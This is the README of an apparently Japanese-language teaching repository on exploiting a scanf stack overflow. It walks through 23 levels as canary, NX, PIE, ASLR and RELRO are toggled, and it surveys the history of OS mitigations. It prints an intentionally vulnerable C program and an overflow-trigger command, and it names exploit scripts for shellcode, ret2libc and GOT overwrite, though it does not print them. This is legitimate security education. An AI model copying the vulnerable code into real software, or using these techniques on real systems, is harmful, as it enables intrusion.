# hello-exploit

[![verify](https://github.com/takano32/hello-exploit/actions/workflows/verify.yaml/badge.svg)](https://github.com/takano32/hello-exploit/actions/workflows/verify.yaml)

> **🤔 脆弱な `scanf` は本当に脆弱なのか？**

たった数行の `hello.c`（`scanf` でバッファオーバーフローするだけ）を題材に、この問い――
**「脆弱な `scanf` は、本当にそのまま乗っ取れるのか？」**――に、
緩和策（防御）を 1 つずつ付け外ししながら**手を動かして答えていく**教材です。

> ⚠️ **【重要】このリポジトリは、自分で管理する環境での学習・検証だけを目的としています。**
> ここで扱う手法を他者のシステムに使わないでください。

## 5分で試す

```console
$ git clone git@github.com:takano32/hello-exploit.git && cd hello-exploit
$ make aarch64 && ./verify.sh --quick      # 23段階を1回ずつ（実測 47 秒）
$ ./exploit_aarch64.py --level Lv5         # 1段階だけログを読みながら見る
$ make list                                # 3アーキの全68段階を、講義番号で横に揃えて見る
```

x86_64 は `make x64 && ./verify_x64.sh --quick`、armhf（32bit ARM）は `make armhf && ./verify_armhf.sh --quick`。
3アーキまとめて回すなら `make verify-all`（`QUICK=1` 並列・実測 69〜86 秒、フル実行は 4分25秒）、夜間と同じ重い通しは `make stress`（約 14 分）。
必要なパッケージは Ubuntu 26.04 なら `build-essential gdb python3-pwntools checksec python3-ropgadget qemu-user` とアーキ別のクロス gcc（詳細・root 無しの手順は [§3](./README.md#3-環境を準備する) と [付録D](./README.md#付録d-実行環境をまたぐクロスビルドqemu)）。

---

## このリポジトリで学べること

1 つの出発点（`buf` のバッファオーバーフロー）でも、**防御の強さや入出力の作り方次第で、結果は「一撃で乗っ取り」から「そもそも乗っ取れない」まで連続的に変わります。**
なお途中からは題材のバグ自体も差し替わります（書式文字列 → `read()` → グローバル配列 → …）。**「緩和策だけを変えた対比」と「バグの種類を変えた対比」は混ざらないように**読んでください。
本教材は、その全域を**やさしい順**に体験していく構成です。

> 📌 **最初に押さえる凡例（アーキ表記と用語の入口）**
> - **アーキ略称**: `x86_64` / `x64`（64bit Intel・AMD）、`AArch64` / `aarch64`（64bit ARM）、`armhf` / `ARM32`（32bit ARM hard-float）。
> - **番号の使い分け**: `Lv1`〜`Lv23` は CLI（`--level`）が取る**段階 ID**（[3アーキ対応表](#3アーキの対応表同じ講義を同じ順で)／[`lessons.py`](./lessons.py) の講義順）、第4章の「レベル N」は講義節順、第5章の `5.x` は節番号です。
> - **主な防御**: **カナリア**（溢れを返す前に検知）・**NX**（データ領域の実行禁止）・**PIE**（本体コードの位置独立化）・**ASLR**（配置アドレスのランダム化）・**RELRO**（GOT の読み取り専用化）。図解と全略語は [0. 前提知識](#0-前提知識スタックオーバーフローと用語) にまとめてあります。
> - **対応表の使い分け**: 冒頭のはしご（x64 の学習順）／[第5章 5.27](#527-段階の対応表aarch64)（aarch64⇔x64 対照）／[第6章 3アーキ表](#3アーキの対応表同じ講義を同じ順で)（全3アーキ横断）／[付録D.3](#d3-32bit-armarmhf)（armhf の解説本編）。

### 難易度のはしご（全体像）

| Lv | 状況 | 有効な防御 | 難易度 | 結果 | 使うもの |
| :---: | --- | --- | :---: | --- | --- |
| [1](#レベル-1-緩和策なし--一撃で-binsh) | 緩和策を全部外す | なし | 易しい | シェルコードで一撃 | `levels_x64/lv01_shellcode.py` |
| [2](#レベル-2-aslr-を有効化--突破口-a) | ASLR を有効化（NX は無効のまま） | ASLR | 普通 | 固定 `jmp rsp` で回避 | `levels_x64/lv02_aslr.py` |
| [3](#レベル-3-nx-も有効化--リークして-ret2libc) | NX も有効化 | NX・ASLR | 難しい | libc をリーク → ret2libc | `exploit_x64.py --level Lv3` |
| [4](#レベル-4-デフォルト防御フル--リーク口が無いと詰む) | デフォルト防御フル（素の `hello`） | Canary・NX・PIE・ASLR | 到達不可 | **リーク口が無く乗っ取れない** | `levels_x64/lv04_default_prot.py` |
| [5](#レベル-5-リーク口が-1-つあると陥落書式文字列バグ) | 防御フル ＋ 書式文字列バグ | Canary・NX・PIE・ASLR | 普通〜難 | リーク → ret2libc で陥落 | `levels_x64/lv05_fmt_leak.py` |
| [6](#レベル-6-入力-api-を-read-にしただけでも陥落) | 防御フル ＋ 入力が `read()` | Canary・NX・PIE・ASLR | 普通〜難 | 書式バグ無しでも陥落 | `levels_x64/lv06_read_leak.py` |
| [7](#レベル-7-部分-relro-の-got-を書き換えるaarch64-の-lv15-と対) | 防御フル ＋ **部分 RELRO** | Canary・NX・PIE・ASLR・RELRO=partial | 難しい | `printf@got` を `system` に | `levels_x64/lv15_got_overwrite.py` |
| [8](#レベル-8-s-で任意の場所を読むaarch64-の-lv19-と対) | 防御フル ＋ 書式文字列バグ（読み出し側） | Canary・NX・PIE・ASLR・Full RELRO | 難しい | GOT を読んで libc を特定 | `levels_x64/lv19_fmt_read.py` |
| [9](#レベル-9-静的リンクlibc-無しで-syscall-を直に組むaarch64-の-lv20-と対) | **静的リンク**（libc.so が無い） | NX・No PIE（libc リーク不可） | 難しい | syscall を直に組んで execve | `levels_x64/lv20_static_syscall.py` |
| [10](#レベル-10-保存-rbp-を壊して-leave-ret-でピボットaarch64-の-lv16-と対) | 保存 RIP に届かない（`read` が 72 バイト） | NX・No PIE | 難しい | rbp を壊して .bss へピボット | `levels_x64/lv16_pivot.py` |
| [11](#レベル-11-ret2dlresolve-で-libc-を漏らさず-system-を呼ぶaarch64-の-lv21-と対) | 部分 RELRO ＋ リーク一切なし | NX・No PIE・Partial RELRO | 最難 | 動的リンカに `system` を解決させる | `levels_x64/lv21_dlresolve.py` |
| [12](#レベル-12-fork-サーバで-canary-を1バイトずつ総当たりaarch64-の-lv13-と対) | 防御フル ＋ fork サーバ | Canary・NX・PIE・ASLR | 普通 | 落ちる/落ちないの1ビットで総当たり | `levels_x64/lv13_fork_canary.py` |
| [13](#レベル-13-pie-の下位2バイトだけ書き換えるaarch64-の-lv18-と対) | PIE 有効（canary なし） | NX・PIE・ASLR | 難しい | 戻り先の下位2バイトだけ書き換え | `levels_x64/lv18_pie_partial.py` |
| [14](#レベル-14-fortify_source-が止めるものaarch64-の-lv22-と対) | 防御フル ＋ FORTIFY_SOURCE（`-O1` 以上） | Canary・NX・PIE・RELRO=full ＋ FORTIFY | 難しい | `%p` 連打は通るが、位置指定 `%N$` と `%hn` の**書き込みは abort** | `levels_x64/lv22_fortify.py` |
| [15](#レベル-15-書式文字列の書き込みでアプリのデータを書き換えるaarch64-の-lv12-と対) | 防御フル ＋ 書式文字列バグ（書き込み側） | Canary・NX・PIE、GOT は RELRO=full で不可 | 難しい | **アプリのデータ**（`g_flag`）を `%hn` で書いて `win` に届く | `levels_x64/lv12_fmt_write.py` |
| [16](#レベル-16-引数を積んでから-libc-の関数を呼ぶ-rop-チェーンaarch64-の-lv11-と対) | NX 有効・No PIE（ROP で引数を積む） | NX のみ | 普通 | `pop rdi; msg; puts@plt; main` のチェーンで `puts` を呼んで main に戻る | `levels_x64/lv11_rop_chain.py` |
| [17](#レベル-17-範囲検査の無い添字で未解決-got-を書き換えるaarch64-の-lv23-と対) | 防御フル ＋ **範囲検査の無い添字**（`grid[i]`） | Canary・NX・PIE・ASLR・RELRO=partial | 難しい | 相対インデックスで未解決 GOT を書き換えて `win` へ | `levels_x64/lv23_int_index.py` |
| [番外](#番外編その他のパターン) | ret2win / 正しい修正 / グローバル変数 / `gets` | さまざま | — | さまざま | `levels_x64/lv07_ret2win.py` ほか |

💡 **「脆弱な `scanf` は本当に脆弱なのか？」への答えを先に**: `scanf` のバッファオーバーフローは確かに本物の脆弱性です。
ただし **「どれだけ危険か」** は、緩和策（カナリア / NX / PIE / ASLR / RELRO）と入出力の作り込み次第で**桁違いに変わります**。
「いつでも乗っ取れる」でも「いつも安全」でもない――それを以下のレベル 1〜6 で実際に見ていきます。

**AArch64（ARM64）も同じ扱い**で、第5章に Lv1〜Lv23 を置いています。ビルドは `make aarch64`、検証は `make verify` が23段階ぶん通します:

- Lv1〜Lv6 と番外（ret2win / safe / global）は x86_64 と同じ並び
- ARM 独自の拡張として Lv10（ret2libc）、Lv11（ROP チェーン）、Lv12（`%hn` 書き込み）、Lv13（fork canary）、Lv14（SROP）、Lv15（部分 RELRO GOT）、Lv16（ピボット）、Lv17（`mprotect`）、Lv18（PIE 部分書き換え）、Lv19（`%s` 読出し）、Lv20（静的 syscall）、Lv21（ret2dlresolve）、Lv22（FORTIFY）、Lv23（範囲検査の無い添字）を収録

---


## いまの状態（aarch64 / x64 / armhf）

- **AArch64（ネイティブ）**: Lv1〜Lv23 の23段階が ALL PASS。`make verify` が clean build から全部回す。確率要素のある段階は各10回で、合格線は `MIN_OK`（**既定 9/10**。理由は下の「合格線」）
- **x86_64（qemu-x86_64 越し）**: `./verify_x64.sh` で Lv2〜Lv9・Lv11〜Lv23（Lv8/Lv9/Lv11/Lv12 および Lv13〜Lv23 を含む計 21 段階。Lv10 は欠番、Lv1 は SKIP）が PASS（`--quick` の実測は PASS=21 FAIL=0 SKIP=1）。
- **armhf（32bit ARM・qemu-arm 越し）**: **Lv1〜Lv23 の23段階（PASS=20 / SKIP=3）**。`./verify_armhf.sh`（確率系は Lv1/Lv5/Lv7/Lv10 が各10回、Lv8 が3回。合格線は `MIN_OK`（既定 9/10、Lv8 は 3/3））。ネイティブ実行は不可（CPU が AArch32 非対応で rc=127）なので、全部 `qemu-arm -L /usr/arm-linux-gnueabihf` 経由
- **まとめて回す**: `make verify-all`（3アーキを**並列**で。実測 69 秒 vs 直列 128 秒、`--quick` 時）。夜間と同じ重い条件は `make stress`（`--repeat 2` ＋確率系10回、実測 14 分・全緑）
- qemu 越しの検証をどこまで信用するかは [付録D.5](#d5-qemu-越しの検証をどこまで信用するか) に実測つきでまとめた

## 目次

- [5分で試す](#5分で試す)
- [このリポジトリで学べること](#このリポジトリで学べること)
- [いまの状態（aarch64 / x64 / armhf）](#いまの状態aarch64--x64--armhf)
- [0. 前提知識：スタックオーバーフローと用語](#0-前提知識スタックオーバーフローと用語)
- [1. 題材の `hello.c` とバグ](#1-題材の-helloc-とバグ)
- [2. 「本当に」脆弱？ ― 緩和策という綱引き](#2-本当に脆弱--緩和策という綱引き)
- [3. 環境を準備する](#3-環境を準備する)
- [4. x86_64 を攻略する（Lv1〜Lv22・Lv10 は欠番＋番外）](#4-x86_64-を攻略するlv1lv22lv10-は欠番番外)
- [5. AArch64（ARM64）を攻略する（Lv1〜Lv23）](#5-aarch64arm64版を攻略する)
- [6. まとめ：危険度は文脈次第](#6-まとめ危険度は文脈次第)
- [検証（`make verify`）](#検証make-verify)
- [付録A. ビルドと実行コマンド一覧](#付録a-ビルドと実行コマンド一覧)
- [付録B. ファイル一覧](#付録b-ファイル一覧)
- [付録C. 失敗集（踏んだ罠と、その正体）](#付録c-失敗集踏んだ罠とその正体)
- [付録D. 実行環境をまたぐ（クロスビルド＋qemu）](#付録d-実行環境をまたぐクロスビルドqemu)
- [参考リンク](#参考リンク)

## 0. 前提知識：スタックオーバーフローと用語

### スタックと「リターンアドレス」

関数が呼ばれると、その関数のローカル変数や「呼び出し元へ戻るためのアドレス（リターンアドレス）」が
**スタック**という領域に積まれます。`hello.c` の `main` の中身はこう並んでいます（アドレスは下に行くほど大きい）。

```text
        アドレス小 ┌───────────────────────────┐  ← buf の先頭（入力はここから書き込まれる）
            │     │  buf[256]  （入力バッファ）   │   ┐
            │     │   "AAAA............AAAA"      │   │ 256 バイト
  入力（溢れ）│     │                              │   ┘
  はこの向き  │     ├───────────────────────────┤  オフセット +264
  へ進む      │     │  スタックカナリア (8B)        │  ← 見張り番（壊れたら異常終了）
            │     ├───────────────────────────┤  オフセット +272
            │     │  保存された RBP (8B)          │  ← 関数フレームの基準（今回は気にしなくてよい）
            ▼     ├───────────────────────────┤  オフセット +280
        アドレス大 │  リターンアドレス (8B)        │  ← main の ret でここへ飛ぶ
                  └───────────────────────────┘
```

`buf` への書き込みが 256 バイトを超えると、矢印の向き（アドレスが大きくなる方向）に溢れて、
**カナリア → RBP → リターンアドレスの順に上書き**できてしまいます。
リターンアドレスを攻撃者の好きな値に書き換えられれば、`ret` で**任意の場所へ実行を飛ばせる**＝乗っ取りです。

```text
【正常】 buf に収まる入力                  【オーバーフロー】 buf を超える入力
┌───────────────┐                        ┌───────────────┐
│ buf: "hello\0"│ ← 安全                  │ buf: "AAAA...A"│ ← あふれる
├───────────────┤                        ├───────────────┤
│ canary（無傷） │ そのまま                │ "AAAAAAAA"     │ ← カナリア破壊
├───────────────┤                        ├───────────────┤
│ ret = 正規番地 │ → 正常に return          │ ret = 0x4141   │ → ここを乗っ取る
└───────────────┘                        └───────────────┘
```

### 緩和策（防御）の用語

| 用語 | 何をするか | 破るには |
| --- | --- | --- |
| **スタックカナリア（canary）** | `buf` と戻り先（リターンアドレス）の間に秘密値を置き、`ret` 直前に壊れていないか検査。壊れていれば `*** stack smashing detected ***` で異常終了（本教材では防衛機能一般を「カナリア」、コード・数値文脈では `canary` と表記） | カナリア値をリーク／総当たり（Lv13） |
| **NX (DEP)** | スタックを実行不可にする。シェルコードを置いても実行できない | ROP / ret2libc / `mprotect`（Lv17） |
| **PIE** | 実行ファイル自身を**位置独立**にする（どこに置くかをランダム化するのはカーネルの ASLR。PIE でない実行ファイルは `.text` が固定のまま） | コードアドレスをリーク（Lv18 のように部分書き換えも可） |
| **ASLR** | スタック・ライブラリ・ヒープ（および **PIE のときは実行ファイル自身**）の配置を実行のたびにランダム化する OS の機能 | libc やコードのベースをリーク |
| **RELRO** | GOT（関数アドレス表）を起動時解決＋読み取り専用（**Full**）にして書き換えを防ぐ。**Partial RELRO** では `.got` は保護されても `.got.plt`（aarch64/x64）や GOT 領域（armhf）への遅延解決スロットが書ける場合がある | 別経路（スタック・アプリデータ・GOT 以外）へ |
| **FORTIFY_SOURCE** | `-O1` 以上で libc 呼び出しを検査付き（`__printf_chk` 等）へ置換。書き込み可能領域にある書式文字列での `%n` や位置指定 `%N$` を実行時に abort（溢れ自体は止めない） | 素の `%p` 連打（Lv22）や書式バグ以外の経路 |

### 攻撃側・調査ツールの用語（索引）

| 用語 | 意味 |
| --- | --- |
| **シェルコード** | 「シェルを起動する」等の短い機械語。NX が無効なら `buf` に置いて実行できる |
| **ROP / ガジェット** | NX があると、既存コードの断片（`pop rdi; ret` 等の**ガジェット**）を数珠つなぎにして目的を達成する手法 |
| **ret2libc / ret2win** | libc 内の `system("/bin/sh")` 等を呼ぶ定番（ret2libc）、または既存の秘匿関数 `win()` に飛ばす初歩のパターン（ret2win） |
| **PLT / GOT** | 共有ライブラリ関数を呼ぶ仕組み（`puts@plt` が `.got.plt` 内の実アドレスへ飛ぶ）。**Full RELRO** では GOT 全体の書き換えを止められる |
| **リーク** | カナリア値やライブラリの配置アドレスなど、本来秘密の情報を漏れ出させること。ASLR / カナリアを破る鍵 |
| **スタックピボット** | `rsp` / `sp` の向き先を `.bss` など攻撃者が制御できる領域へ切り替える手法（Lv16） |
| **SROP（Sigreturn-oriented Programming）** | シグナル復帰 `rt_sigreturn` を使い、偽の `rt_sigframe` から全レジスタを 1 回の syscall で一括復元する手法（Lv14 / [5.19](#519-lv14-sroprt_sigreturn) / [付録D.6](#d6-x64-の-srop-段階qemu-越しに通した)） |
| **ret2dlresolve** | 動的リンカのシンボル解決機構 `_dl_runtime_resolve` に偽のシンボル表・再配置表を食わせ、libc リーク無しで `system` 等を解決させる手法（Lv21） |
| **`qemu-user` / `pwntools`** | `qemu-user` は異種アーキバイナリを Linux 上で動かすユーザー空間エミュレータ（[付録D](#付録d-実行環境をまたぐクロスビルドqemu)）。`pwntools` は `ELF`/`ROP`/`process` を担う Python ライブラリ |

> 🔑 **この教材の一番のポイントは「リーク」です。** カナリアも ASLR も PIE も「攻撃者がアドレス／秘密値を知らない」前提で強いので、
> リークが 1 つ成立すると連鎖的に崩れます。ただし**リークは最も一般的な突破口であって、必須ではありません**。
>
> - **リークがある** → カナリア値を復元し、PIE / libc のベースを出して飛び先を決められる → 乗っ取りが一気に楽になる
> - **リークが無い** → カナリア・PIE・ASLR の壁は残る（この題材では乗っ取りに届かない）が、**総当たり・部分書き換え・
>   ret2dlresolve のように、リークを使わずに越える道もある**
> - **NX はリークでは外れない** — NX を迂回するのはコード再利用（ROP / ret2libc）で、リークはその飛び先を決めるために要るだけ。
>   aarch64 の Lv3 は `.text` の固定ガジェットなので、**リーク無しで NX を素通りする**
>
> リークを使わない段階: **Lv7**（ret2win）/ **Lv13**（fork サーバのカナリア総当たり）/ **Lv18**（PIE の下位バイト書き換え）/
> **Lv21**（ret2dlresolve）。逆に Lv4 の「届かない」は**単発の stdin・fork サーバではない題材**での結論です。

---

## 1. 題材の `hello.c` とバグ

まずは題材のプログラムです。

```c
#include <stdio.h>

int main(void)
{
    char buf[256];

    /* 幅指定なし: 256 バイトを超える入力でスタックバッファオーバーフローする */
    while (scanf("%s", buf) == 1) {
        printf("%s\n", buf);
    }
    return 0;
}
```

標準入力から空白区切りで単語を読み、そのまま echo するだけの小さなプログラムです。

```console
$ make
$ echo "hello world" | ./hello
hello
world
```

### どこが「脆弱」なのか

問題は `scanf("%s", buf)` の一行です。`%s` は **空白（スペース・タブ・改行）が来るまで**読み続けますが、
`scanf` には「`buf` は何バイトまで」という情報が渡っていません。だから 257 バイト以上を流し込むと `buf` を溢れ、
スタック上の隣（カナリアやリターンアドレス）を破壊します。これが **スタックバッファオーバーフロー**
（主バグは [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)・
[CWE-120: Buffer Copy without Checking Size](https://cwe.mitre.org/data/definitions/120.html)、一般分類は
[CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)、サイズ境界を省ける `scanf("%s")` / `gets()` の API 選択は
[CWE-676: Use of Potentially Dangerous Function](https://cwe.mitre.org/data/definitions/676.html)）です。

```text
   入力 "AAAA....(5000文字)....AAAA"
        │
        ▼  scanf("%s", buf) は長さを見ずに全部コピーしてしまう
   ┌──────────┬─────────┬───────┬────────────────┐
   │ buf[256] │ canary  │  RBP  │ リターンアドレス │
   └──────────┴─────────┴───────┴────────────────┘
   │←─ 256B ─→│         ↑ ここまで溢れて上書きされる ↑
   └──────────────────── 5000B 書き込み ───────────────────→ さらに先へ
```

```console
$ python3 -c 'print("A" * 5000)' | ./hello
```

### 正しい直し方

`scanf` を使うなら**フィールド幅**でバッファサイズを超えないようにします（これがこの教材で唯一「直すべき」コードです）。

```c
/* buf[256] に対して終端 '\0' のぶんを残し、最大 255 文字まで */
while (scanf("%255s", buf) == 1) {
    printf("%s\n", buf);
}
```

`fgets(buf, sizeof(buf), stdin)` のように**読み込む最大バイト数を明示する API** を使うのも有効です。
（この修正版は [`hello_safe.c`](./hello_safe.c) として実際に「溢れない」ことを確かめます → [番外編](#番外編その他のパターン)）。

後半で扱う**書式文字列バグ**（[CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)）についても、直し方は明確に2段で押さえます:

- **固定書式文字列を使う（根本対策）**: `printf(buf)` のように外部入力を書式引数に渡さず、必ず `printf("%s\n", buf)` や `fputs(buf, stdout)` を使う
- **コンパイル時の警告・防御**: `-Wformat-security`（理想は `-Werror=format-security`）で非リテラル書式をビルド時に止め、`_FORTIFY_SOURCE=2`（`-O1` 以上）で書き込み可能な領域にある書式からの `%n` / `%N$` を実行時に abort させる（Lv22 の実験）

---

## 2. 「本当に」脆弱？ ― 緩和策という綱引き

「`scanf("%s")` は危険」は正しいのですが、**「だから今すぐ乗っ取れる」とは限りません**。
現代のコンパイラと OS は、こうしたバグを*悪用しにくく*する緩和策（[前章の用語表](#0-前提知識スタックオーバーフローと用語)参照）を備えています。

つまり**同じソースコードでも、ビルドオプションと実行環境次第で「クラッシュするだけ」にも「乗っ取られる」にもなり得る**。
「脆弱なコード」と「実際に悪用可能なコード」は別物で、その差を埋めている（または埋めきれていない）のが緩和策です。
本教材はその差を**手を動かして観察**します。

まずは自分の環境で `hello` にどの防御が効いているか見てみましょう。

```console
$ checksec --file=./hello
RELRO           STACK CANARY      NX            PIE
Full RELRO      Canary found      NX enabled    PIE enabled      # さらに ASLR も有効
# ↑ 見たい4列だけ抜いた簡略表示。checksec 2.6.0 は実際には12列を出す（§4 の実出力を参照）

# 巨大入力を与えると、カナリアが検知して止まる
$ python3 -c 'print("A" * 5000)' | ./hello
*** stack smashing detected ***: terminated
Aborted (core dumped)
```

素の `hello` は防御フル。だからこそ、まずは**防御を全部外したバイナリ**から始めて、1 つずつ有効化していきます。

### 📜 コラム：これらの保護機能は、なぜ・どう生まれたのか（歴史）

> このコラムは深掘りです。読み飛ばしても本編には影響しません。

**問題の本質**は 2 つあります。1 つは、ノイマン型コンピュータが**コードとデータを同じメモリに混在**させること
（データのつもりで書いた入力を、CPU が機械語として実行してしまえる）。もう 1 つは、スタック上で
**「ユーザーが書き込むバッファ」と「制御用のリターンアドレス」が隣り合っている**こと。
古い CPU には「このページはデータだから実行禁止」「配置を毎回ずらす」といった仕組みが無く、
溢れた入力がそのまま動いたり、戻り先を書き換えられたりしました。本教材のレベル1（一撃で乗っ取り）は、
**昔はどこでも“ふつう”だった世界**そのものです。

ビット幅ごとの、大まかな流れ:

| 時代 / 代表 CPU | メモリ保護の状況 | 当時の事情・追加された保護 |
| --- | --- | --- |
| **8 ビット**（6502, Z80, 8080 / 1970-80 年代の家庭用機） | 保護機構なし。単一アドレス空間で誰でもどこでも読み書き・実行。6502 のスタックは `$0100-$01FF` の **256 バイト固定** | そもそも単一ユーザー機。「セキュリティ」より暴走・フリーズの問題 |
| **16 ビット**（8086 / 80286 / MS-DOS 時代） | 8086 リアルモードは保護なし（`segment:offset` の平面）。80286 で**プロテクトモード**（特権リング・セグメント長制限）が登場するも、DOS は実質リアルモードのまま | バッファ溢れは多発したが、単一ユーザー DOS では“クラッシュ”止まりが大半 |
| **32 ビット**（i386 / 1985〜 / Linux・WinNT） | **MMU ＋ ページング ＋ 仮想記憶 ＋ 特権分離（ring 0/3）**。プロセスごとに独立空間 | ネットワーク化・多ユーザー化で**溢れが「攻撃」に**。緩和策がこの時代に続々登場（下記） |
| **64 ビット**（x86-64 / 2003〜） | PTE に**ハードウェア NX ビット**が入り、W^X（書き込みと実行の排他）が安価に。広大な空間で **ASLR が強力**に | さらに SMEP/SMAP、Intel CET（シャドースタック / IBT）、ARM PAC/BTI など、ROP 対策が CPU 機能として追加 |

32 ビット時代に「攻撃」として広く認識されるきっかけになった節目（プラットフォーム共通）:

- **1988 Morris Worm** … `fingerd` の `gets()` スタックオーバーフローを突いた初期のインターネットワーム（**CVE 番号制度の開始（1999年）以前**の事例。技術的記録は [RFC 1135](https://www.rfc-editor.org/rfc/rfc1135)）。
- **1996「Smashing the Stack for Fun and Profit」**（Aleph One, Phrack 49）… スタックスマッシュ手法を世に広めた古典。

ここからは **OS ごと**（Linux → Windows → macOS）、最後に **CPU（ARM）** の歩みを見ていきます。

**Linux の歩み**（最初から保護メモリ。対策はカーネルと toolchain の両輪）:

Linux は 1991 年の登場時から i386 のプロテクトモードを使い、**プロセスごとの仮想空間と特権分離を最初から**備えていました
（DOS や Classic Mac OS と違い、土台の保護はあった）。その上に、カーネルとコンパイラ／libc の双方で緩和策が積み上がります。

| 時期 | カーネル / 基本機能 | 追加された主な保護（toolchain 含む） |
| --- | --- | --- |
| 1991〜 | i386 保護モード、プロセス毎の仮想空間、ring 0/3 | アーキ的分離のみ（canary/NX/ASLR はまだ） |
| 1998-2003 | — | **StackGuard（1998）→ ProPolice/SSP（2003）** ＝ GCC のスタックカナリア |
| 2000-2001 | — | **PaX**：NX が無い 32 ビットで実行不可を**エミュレート**、**ASLR の先駆け** |
| 2003-2005 | **SELinux**（2003 にマージ）、NX ビット対応、**ASLR を本体採用（2.6.12 / 2005）** | NX / ASLR が標準路線に。**FORTIFY_SOURCE**（glibc・2004 頃） |
| 2010 年代 | **KASLR**（3.14 / 2014）、**seccomp-bpf**（2012）、namespaces/cgroups（コンテナ） | distro が **PIE / Full RELRO / `-fstack-protector-strong` を既定化**（2014-2017 頃） |
| 近年 | SMEP/SMAP 活用、カーネル CFI（clang）、Shadow Call Stack（ARM）、lockdown | **`_FORTIFY_SOURCE=3`**（glibc 2.34 / 2021〜）など強化が継続 |

**Windows の歩み**（独自の保護が多く、土台そのものの刷新も経た）:

まず前提として、初期の Windows（1.x〜3.x、95/98/Me）は **MS-DOS の上で動く／DOS を内蔵する**設計でした。
互換性のために 16 ビットの作法を引きずり、メモリ保護も緩く（プロセス間の分離が弱く、1 本のアプリの暴走が
システム全体を道連れにしがち）でした。これに対し **1993 年の Windows NT は、DOS とは無関係に一から設計**された
別系統で、プロセスごとの仮想空間と特権分離（ring 0/3）を最初から備えます。消費者向けも
**Windows XP（2001）で NT 系へ統一**され、DOS ベースの 9x 系は幕を閉じました。
**現在の Windows はすべて NT カーネル**で、以下の緩和策はこの“刷新された土台”の上に成り立っています
（裏返せば、DOS 互換に縛られていた時代は強力な緩和策を載せる土台そのものが無かった、とも言えます）。

バージョンごとに、基本機能と保護が次のように積み上がりました（カッコ内はカーネル世代 / 年）:

| Windows | 基本機能の強化 | 追加された主な保護 |
| --- | --- | --- |
| 3.x（DOS 上 / 1990-92） | GUI、386 拡張モードで仮想記憶（ただし協調的マルチタスク） | ほぼ無し |
| 95 / 98 / Me（9x・DOS ベース / 1995-2000） | 32 ビット Win32 とプリエンプティブ化（16 ビット互換を多く残す） | 実質無し（保護が弱く、1 本のアプリの暴走がシステムを巻き込む） |
| NT 3.1〜4.0（NT 新規 / 1993-96） | プロセス毎の仮想空間、特権分離（ring 0/3）、プリエンプティブ、NTFS、HAL | アーキテクチャ的な分離（ただし canary/DEP/ASLR はまだ無い） |
| 2000（NT 5.0 / 2000） | Active Directory など企業向け機能 | 個別の溢れ対策はまだ |
| **XP**（NT 5.1 / 2001） | **消費者向けも NT に統一**、Windows ファイアウォール（SP2 で既定 ON） | **DEP**（SP2・NX 活用）、コンパイラの **/GS**・**SafeSEH** |
| **Vista**（NT 6.0 / 2007） | **UAC**（既定権限を下げる）、Integrity Level、64 ビットでドライバ署名強制・PatchGuard | **ASLR**、**SEHOP**（SP1） |
| 7（NT 6.1 / 2009） | 安定化・最適化が中心 | DEP/ASLR の運用強化 |
| 8 / 8.1（NT 6.2/6.3 / 2012-13） | **Secure Boot**（UEFI）、AppContainer、高エントロピー ASLR | **CFG**（Control Flow Guard・Windows 8.1 Update 3 / 2014-11） |
| **10**（NT 10.0 / 2015） | 仮想化ベースセキュリティ **VBS/HVCI**、Credential/Device Guard、Exploit Guard（EMET 後継） | **CET / Hardware-enforced Stack Protection**（2020〜） |
| 11（2021） | **VBS/HVCI 既定 ON**、TPM 2.0・Secure Boot 必須など前提を引き上げ | 上記を標準化、Smart App Control など |

補足として **SEH overwrite** は Windows 特有の手口です。例外ハンドラのポインタがスタック上にあり、
リターンアドレスでなく**それ**を書き換えて制御を奪います（上表の **SafeSEH / SEHOP** がその対策）。
当時のワームは **Code Red**（2001, IIS / CVE-2001-0500）/ **SQL Slammer**（2003 発生・2002 公開, SQL Server / CVE-2002-0649）/ **Blaster**（2003, Microsoft RPC DCOM / CVE-2003-0352）/ **Sasser**（2004 発生, LSASS / CVE-2003-0533）など、
いずれも **DEP・ASLR 普及前**を突きました。

**macOS の歩み**（Classic から Unix ベースへ、土台を刷新）:

初期の **Classic Mac OS（System 1〜Mac OS 9 / 1984-2001）** は協調的マルチタスクで**メモリ保護が無く**、
1 本のアプリの暴走がシステム全体を巻き込みました（Windows 9x と似た弱点）。**2001 年の Mac OS X** で、
NeXTSTEP 由来の **Darwin（XNU ＝ Mach ＋ BSD）** という Unix ベースに**全面刷新**され、保護メモリ・プリエンプティブ・
特権分離を獲得します（Windows の NT 移行に相当）。CPU も 68k → PowerPC → Intel（2006）→ **Apple Silicon（ARM・2020）** と移りました。

| 時期 / 版 | カーネル / 基本機能 | 追加された主な保護 |
| --- | --- | --- |
| Classic（〜Mac OS 9 / 2001） | 協調的マルチタスク、**メモリ保護なし** | ほぼ無し |
| Mac OS X 10.0〜（2001〜） | **Darwin/XNU（Mach+BSD・Unix ベース）に全面刷新**、保護メモリ・特権分離 | スタックカナリア（コンパイラ）。Intel 移行（2006）で **NX 活用** |
| 10.5 Leopard（2007） | — | **ASLR（部分的）**、**サンドボックス**（seatbelt） |
| 10.8 Mountain Lion（2012） | — | **完全な ASLR・KASLR**、**Gatekeeper**（署名・公証で実行を制限） |
| 10.11 El Capitan（2015） | — | **SIP（System Integrity Protection）**：root でもシステム改変・コード注入を不可に |
| Apple Silicon（2020〜） | **ARM へ移行**（Rosetta 2 で互換） | **PAC**（ポインタ署名）標準、**厳格な W^X**（JIT は要権限）、Hardened Runtime |

（iOS / iPadOS はさらに厳格で、強制コード署名とサンドボックスが前提です）。

**ARM の歩み**（スマホから、近年は PC・サーバでも主流）:

- リターンアドレスは **LR（リンクレジスタ）** に入り、非リーフ関数ではスタックに退避される → x86 と同じく、溢れでそこを狙える。ただし **aarch64 の prologue は保存ペアをバッファより低いアドレスに置く**（`stp x29, x30, [sp, #-272]!` で保存 `x30` は `buf` の下になる）ので、**同じ関数の中での上方向の溢れでは戻り先に届かないことがある**（5.2 の実測: `main` の中の `char buf[256]` に 8000 バイト流しても rc=0）。届くのは、バッファを持つ関数の保存 `x30` を**呼び出し元のフレーム側**で狙う形（本教材の `vuln()` はその形）。
- **XN（eXecute Never / ARMv6・2002〜）** … NX 相当の実行禁止ビット。
- **PAC（Pointer Authentication / ARMv8.3・2016、Apple A12・2018 以降が代表例）** … リターンアドレス等のポインタに暗号署名を付け、改ざんを使用時に検知（強力な ROP/JOP 対策）。
